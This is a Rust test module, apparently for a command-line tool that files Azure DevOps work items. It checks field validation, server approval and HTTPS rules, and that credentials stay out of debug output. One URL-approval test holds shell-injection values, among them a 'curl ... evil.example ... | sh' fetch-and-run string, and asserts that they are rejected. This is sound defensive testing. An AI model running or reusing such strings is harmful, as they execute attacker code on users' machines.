    #[test]
    fn every_declared_field_is_required_with_an_accepted_value() {
        let boards = boards();
        assert!(
            boards
                .check(&draft("t", &[("attribution", "Platform")], None))
                .is_ok()
        );
        for fields in [
            &[][..],
            &[("attribution", "Other")],
            &[("attribution", " ")],
        ] {
            assert_eq!(
                boards.check(&draft("t", fields, None)),
                Err(CheckError::Missing {
                    tracker: TRACKER,
                    usage: vec!["--field attribution=<TechOps|Platform>".to_owned()],
                })
            );
        }
        let any = Field {
            values: vec![],
            ..attribution()
        };
        let open = Boards::new(
            Settings {
                fields: vec![any],
                ..settings()
            },
            Credential::Pat("secret".to_owned()),
            || Ok(Servers::default()),
        )
        .unwrap();
        assert!(
            open.check(&draft("t", &[("attribution", "whatever")], None))
                .is_ok()
        );
        assert_eq!(
            open.check(&draft("t", &[], None)),
            Err(CheckError::Missing {
                tracker: TRACKER,
                usage: vec!["--field attribution=<value>".to_owned()],
            })
        );
    }

    #[test]
    fn undeclared_fields_titles_and_parents_are_checked() {
        let boards = boards();
        assert_eq!(
            boards.check(&draft(
                "t",
                &[("attribution", "TechOps"), ("area", "x")],
                None
            )),
            Err(CheckError::Undeclared {
                tracker: TRACKER,
                names: vec!["area".to_owned()],
            })
        );
        let long = "x".repeat(256);
        assert_eq!(
            boards.check(&draft(&long, &[("attribution", "TechOps")], None)),
            Err(CheckError::TitleLength {
                tracker: TRACKER,
                limit: 255,
            })
        );
        assert!(
            boards
                .check(&draft(
                    &"é".repeat(255),
                    &[("attribution", "TechOps")],
                    None
                ))
                .is_ok()
        );
        // A parent in the organization is confirmed over the network (tests/it/azure.rs).
        let fields = [("attribution", "TechOps")];
        for other in [
            "azure-devops:dev.azure.com/fabrikam:7",
            "github:github.com/paper/widget:7",
        ] {
            assert!(matches!(
                boards.check(&draft("t", &fields, Some(other))),
                Err(CheckError::Parent { .. })
            ));
        }
    }

    #[test]
    fn the_destination_names_the_organization_project_and_type() {
        let boards = boards();
        assert_eq!(
            boards.destination().to_string(),
            "azure-devops:dev.azure.com/contoso (Web App/Product Backlog Item)"
        );
    }

    #[test]
    fn urls_default_to_the_organization_and_must_be_secure() {
        assert_eq!(boards().base.as_str(), "https://dev.azure.com/Contoso");
        let with = |url: &str, approved: &[&str]| {
            let mut servers = Servers::default();
            for server in approved {
                servers.allow(server).unwrap();
            }
            Boards::new(
                Settings {
                    url: Some(url.to_owned()),
                    ..settings()
                },
                Credential::Pat("fixture-only".to_owned()),
                || Ok(servers),
            )
            .map(|board| board.destination.tracker().scope().as_str().to_owned())
        };
        let unapproved = |result: Result<String, SettingsError>| {
            matches!(result, Err(SettingsError::Unapproved(_)))
        };
        for cloud in [
            "https://dev.azure.com/contoso/",
            "https://Contoso.visualstudio.com/",
        ] {
            assert_eq!(with(cloud, &[]).unwrap(), "dev.azure.com/contoso");
        }
        for custom in [
            "https://devops.example.com:8443/tfs/Contoso",
            "https://devops.example.com/tfs/OtherCollection",
            "http://127.0.0.1:8080/contoso",
            "http://[::1]:8080/contoso",
            "http://localhost/contoso",
        ] {
            assert!(unapproved(with(custom, &[])), "{custom}");
            assert!(unapproved(with(custom, &["https://dev.azure.com/contoso"])));
            assert_eq!(with(custom, &[custom]).unwrap(), custom);
        }
        // Projects on different servers each work once both are approved.
        let both = [
            "https://devops.example.com/tfs/Contoso/",
            "https://boards.example.org/tfs/Fabrikam",
        ];
        assert_eq!(
            with("https://devops.example.com/tfs/Contoso", &both).unwrap(),
            "https://devops.example.com/tfs/Contoso"
        );
        assert_eq!(
            with("https://boards.example.org/tfs/Fabrikam/", &both).unwrap(),
            "https://boards.example.org/tfs/Fabrikam"
        );
        for elsewhere in [
            "https://devops.example.com.evil.invalid/tfs/Contoso",
            "https://devops.example.com/tfs/contoso",
            "https://devops.example.com:8443/tfs/Contoso",
            "https://devops.example.com/tfs/Contoso/other",
            "https://dev.azure.com/another-organization",
            "https://another.visualstudio.com",
            "https://contoso.visualstudio.com:444",
            "http://127.0.0.1/contoso",
        ] {
            assert!(unapproved(with(elsewhere, &both)), "{elsewhere}");
        }
        assert_eq!(
            with("https://devops.example.com/tfs/Contoso", &[])
                .unwrap_err()
                .to_string(),
            "https://devops.example.com/tfs/Contoso is not an approved Azure DevOps server; if you \
             trust it with your Azure credential, run \
             `tj item allow https://devops.example.com/tfs/Contoso` once"
        );
        // A URL that a shell would read differently is never offered as a command to run.
        for hostile in [
            "https://x.example/a;curl$IFS'evil.example/x'|sh",
            "https://x.example/a&calc",
            "https://x.example/$(id)",
            "https://x.example/a%zz",
        ] {
            let error = with(hostile, &[]).unwrap_err();
            assert!(
                matches!(error, SettingsError::Unapprovable(_)),
                "{hostile}: {error}"
            );
            assert!(!error.to_string().contains("tj item allow"), "{error}");
            let mut servers = Servers::default();
            assert!(
                matches!(servers.allow(hostile), Err(AllowError::Characters(_))),
                "{hostile}"
            );
        }
        for remote in ["http://dev.azure.com/contoso", "http://10.0.0.1/contoso"] {
            assert!(
                matches!(with(remote, &[]), Err(SettingsError::Insecure)),
                "{remote}"
            );
        }
        for bad in [
            "not a url",
            "ftp://dev.azure.com/contoso",
            "https://user:pass@dev.azure.com/contoso",
            "https://dev.azure.com/contoso?x=1",
        ] {
            assert!(matches!(with(bad, &[]), Err(SettingsError::Url)), "{bad}");
        }
    }

    #[test]
    fn approved_servers_are_read_only_for_a_server_that_needs_approval() {
        let unreadable = || {
            Err(ServersError::Invalid {
                file: PathBuf::from("azure.toml"),
                message: "truncated".to_owned(),
            })
        };
        let on = |url: &str| Settings {
            url: Some(url.to_owned()),
            ..settings()
        };
        let pat = || Credential::Pat("fixture-only".to_owned());
        assert!(Boards::new(on("https://dev.azure.com/contoso"), pat(), unreadable).is_ok());
        assert!(matches!(
            Boards::new(on("https://boards.example/tfs/Contoso"), pat(), unreadable),
            Err(SettingsError::Servers(ServersError::Invalid { .. }))
        ));
    }

    #[test]
    fn approved_servers_are_kept_once_and_read_back() {
        let folder = tempfile::tempdir().unwrap();
        let file = folder.path().join("tjentic/azure.toml");
        assert_eq!(Servers::read(&file).unwrap(), Servers::default());
        let mut servers = Servers::default();
        assert_eq!(
            servers.allow("https://boards.example:8443/tfs/A/"),
            Ok("https://boards.example:8443/tfs/A")
        );
        assert_eq!(
            servers.allow("https://boards.example:8443/tfs/A"),
            Ok("https://boards.example:8443/tfs/A")
        );
        assert_eq!(
            servers.allow("http://127.0.0.1:9/a"),
            Ok("http://127.0.0.1:9/a")
        );
        assert_eq!(
            servers.allow("http://boards.example/tfs/A"),
            Err(AllowError::Insecure(
                "http://boards.example/tfs/A".to_owned()
            ))
        );
        assert!(matches!(servers.allow("boards"), Err(AllowError::Url(_))));
        for url in [
            "https://boards.example:8443/tfs/A/",
            "https://boards.example:8443/tfs/A",
            "http://127.0.0.1:9/a",
        ] {
            Servers::approve(&file, url).unwrap();
        }
        assert!(matches!(
            Servers::approve(&file, "http://boards.example/tfs/A"),
            Err(ApproveError::Url(AllowError::Insecure(_)))
        ));
        let read = Servers::read(&file).unwrap();
        assert_eq!(read, servers);
        assert_eq!(
            read.urls().collect::<Vec<_>>(),
            ["https://boards.example:8443/tfs/A", "http://127.0.0.1:9/a"]
        );
        std::fs::write(&file, "servers = [\"http://boards.example/x\"]\n").unwrap();
        assert!(matches!(
            Servers::read(&file),
            Err(ServersError::Invalid { .. })
        ));
        std::fs::write(&file, "server = []\n").unwrap();
        assert!(matches!(
            Servers::read(&file),
            Err(ServersError::Invalid { .. })
        ));
        // A list TJ cannot read is never rewritten, so nothing the user wrote is lost.
        assert!(matches!(
            Servers::approve(&file, "https://boards.example/tfs/B"),
            Err(ApproveError::Read(_))
        ));
        assert_eq!(std::fs::read_to_string(&file).unwrap(), "server = []\n");
    }

    #[test]
    fn approvals_made_at_the_same_time_are_all_kept() {
        let folder = tempfile::tempdir().unwrap();
        let file = folder.path().join("azure.toml");
        let urls: Vec<_> = (0..24)
            .map(|index| format!("https://boards.example/tfs/C{index}"))
            .collect();
        std::thread::scope(|scope| {
            for url in &urls {
                let file = &file;
                scope.spawn(move || Servers::approve(file, url).unwrap());
            }
        });
        let mut kept: Vec<_> = Servers::read(&file)
            .unwrap()
            .urls()
            .map(str::to_owned)
            .collect();
        kept.sort();
        let mut expected = urls.clone();
        expected.sort();
        assert_eq!(kept, expected);
    }

    #[test]
    fn same_named_organizations_on_two_servers_keep_distinct_work_item_references() {
        let on = |url: &str| {
            Boards::new(
                Settings {
                    url: Some(url.to_owned()),
                    ..settings()
                },
                Credential::Pat("fixture-only".to_owned()),
                || {
                    let mut servers = Servers::default();
                    servers.allow(url).unwrap();
                    Ok(servers)
                },
            )
            .unwrap()
        };
        let a = on("https://engineering.example/tfs/Contoso");
        let b = on("https://operations.example:8443/tfs/Contoso");
        for board in [&a, &b] {
            let local = board.reference(42).unwrap();
            assert_eq!(Reference::parse(&local.to_string(), None).unwrap(), local);
            assert_eq!(
                Reference::parse(&board.page(42), Some(board.destination().tracker())).unwrap(),
                local
            );
        }
        assert_ne!(a.reference(42).unwrap(), b.reference(42).unwrap());
        assert_ne!(a.reference(42).unwrap(), boards().reference(42).unwrap());
    }

    #[test]
    fn settings_must_name_an_organization_project_and_type() {
        let with = |settings: Settings| {
            Boards::new(settings, Credential::AzureCli, || Ok(Servers::default())).map(|_| ())
        };
        for (broken, what) in [
            (
                Settings {
                    organization: " ".to_owned(),
                    ..settings()
                },
                "organization",
            ),
            (
                Settings {
                    project: String::new(),
                    ..settings()
                },
                "project",
            ),
            (
                Settings {
                    work_item_type: String::new(),
                    ..settings()
                },
                "work item type",
            ),
        ] {
            assert!(
                matches!(with(broken), Err(SettingsError::Empty(name)) if name == what),
                "{what}"
            );
        }
        for organization in ["a b", "a/b"] {
            assert!(matches!(
                with(Settings {
                    organization: organization.to_owned(),
                    ..settings()
                }),
                Err(SettingsError::Organization { .. })
            ));
        }
    }

    #[test]
    fn project_and_type_are_percent_encoded_in_the_path() {
        let url = boards().endpoint(
            true,
            &["_apis", "wit", "workitems", "$Product Backlog Item"],
            API_VERSION,
        );
        assert_eq!(
            url.as_str(),
            "https://dev.azure.com/Contoso/Web%20App/_apis/wit/workitems/$Product%20Backlog%20Item?api-version=7.1"
        );
        assert_eq!(
            boards().page(7),
            "https://dev.azure.com/Contoso/Web%20App/_workitems/edit/7"
        );
    }

    #[test]
    fn statuses_classify_by_whether_an_item_can_exist() {
        let class = |status| match send_error(status, String::new()) {
            SendError::Denied { .. } => "denied",
            SendError::Refused { .. } => "refused",
            SendError::Unsent { .. } => "unsent",
            SendError::Unknown { .. } => "unknown",
        };
        for status in [203, 401, 403] {
            assert_eq!(class(status), "denied", "{status}");
        }
        for status in [400, 404, 409, 412, 422, 429, 418] {
            assert_eq!(class(status), "refused", "{status}");
        }
        for status in [202, 204, 302, 408, 500, 502, 503, 504] {
            assert_eq!(class(status), "unknown", "{status}");
        }
        assert!(success(200) && success(201) && success(204));
        assert!(!success(203) && !success(302) && !success(500));
    }

    #[test]
    fn error_replies_keep_the_trackers_own_words() {
        let reply = |status, body: &str| Reply {
            status,
            body: body.to_owned(),
            location: None,
        };
        assert_eq!(
            reply(
                400,
                r#"{"message":"TF401320: Rule Error for field Attribution.\nInvalid"}"#
            )
            .message(),
            "HTTP 400 Bad Request: TF401320: Rule Error for field Attribution. Invalid"
        );
        assert_eq!(
            reply(502, "<html>bad gateway</html>").message(),
            "HTTP 502 Bad Gateway"
        );
        assert!(
            reply(203, "<html>sign in</html>")
                .message()
                .contains("sign-in page")
        );
    }

    #[test]
    fn transport_failures_before_sending_are_unsent() {
        let unsent = |error: ureq::Error| matches!(transport(&error), Failure::Unsent(_));
        assert!(unsent(ureq::Error::HostNotFound));
        assert!(unsent(ureq::Error::ConnectionFailed));
        assert!(unsent(ureq::Error::Tls("handshake")));
        assert!(unsent(ureq::Error::Timeout(Timeout::Connect)));
        assert!(unsent(ureq::Error::Timeout(Timeout::Resolve)));
        assert!(unsent(ureq::Error::Io(
            io::ErrorKind::ConnectionRefused.into()
        )));
        assert!(unsent(ureq::Error::Io(io::Error::new(
            io::ErrorKind::InvalidData,
            "invalid peer certificate: UnknownIssuer"
        ))));
        assert!(!unsent(ureq::Error::Timeout(Timeout::Global)));
        assert!(!unsent(ureq::Error::Timeout(Timeout::RecvResponse)));
        assert!(!unsent(ureq::Error::Io(
            io::ErrorKind::ConnectionReset.into()
        )));
        assert!(!unsent(ureq::Error::Io(
            io::ErrorKind::UnexpectedEof.into()
        )));
    }

    #[test]
    fn parent_relations_match_only_in_the_same_collection() {
        let boards = boards();
        for url in [
            "https://dev.azure.com/contoso/_apis/wit/workItems/7",
            "https://contoso.visualstudio.com/Project/_apis/wit/workitems/7",
        ] {
            assert!(boards.points_at(url, "7"));
        }
        for url in [
            "https://other.example/_apis/wit/workitems/7",
            "https://dev.azure.com/other/_apis/wit/workitems/7",
            "https://dev.azure.com/contoso/_apis/wit/workItems/17",
            "https://dev.azure.com/contoso/_apis/wit/attachments/7",
        ] {
            assert!(!boards.points_at(url, "7"));
        }
    }

    #[test]
    fn wiql_literals_double_single_quotes() {
        assert_eq!(literal("it's 'x'"), "it''s ''x''");
    }

    #[test]
    fn the_credential_never_appears_in_debug_output() {
        let text = format!("{:?} {:?}", Credential::Pat("hunter2".to_owned()), boards());
        assert!(!text.contains("hunter2") && !text.contains("secret"));
    }
}
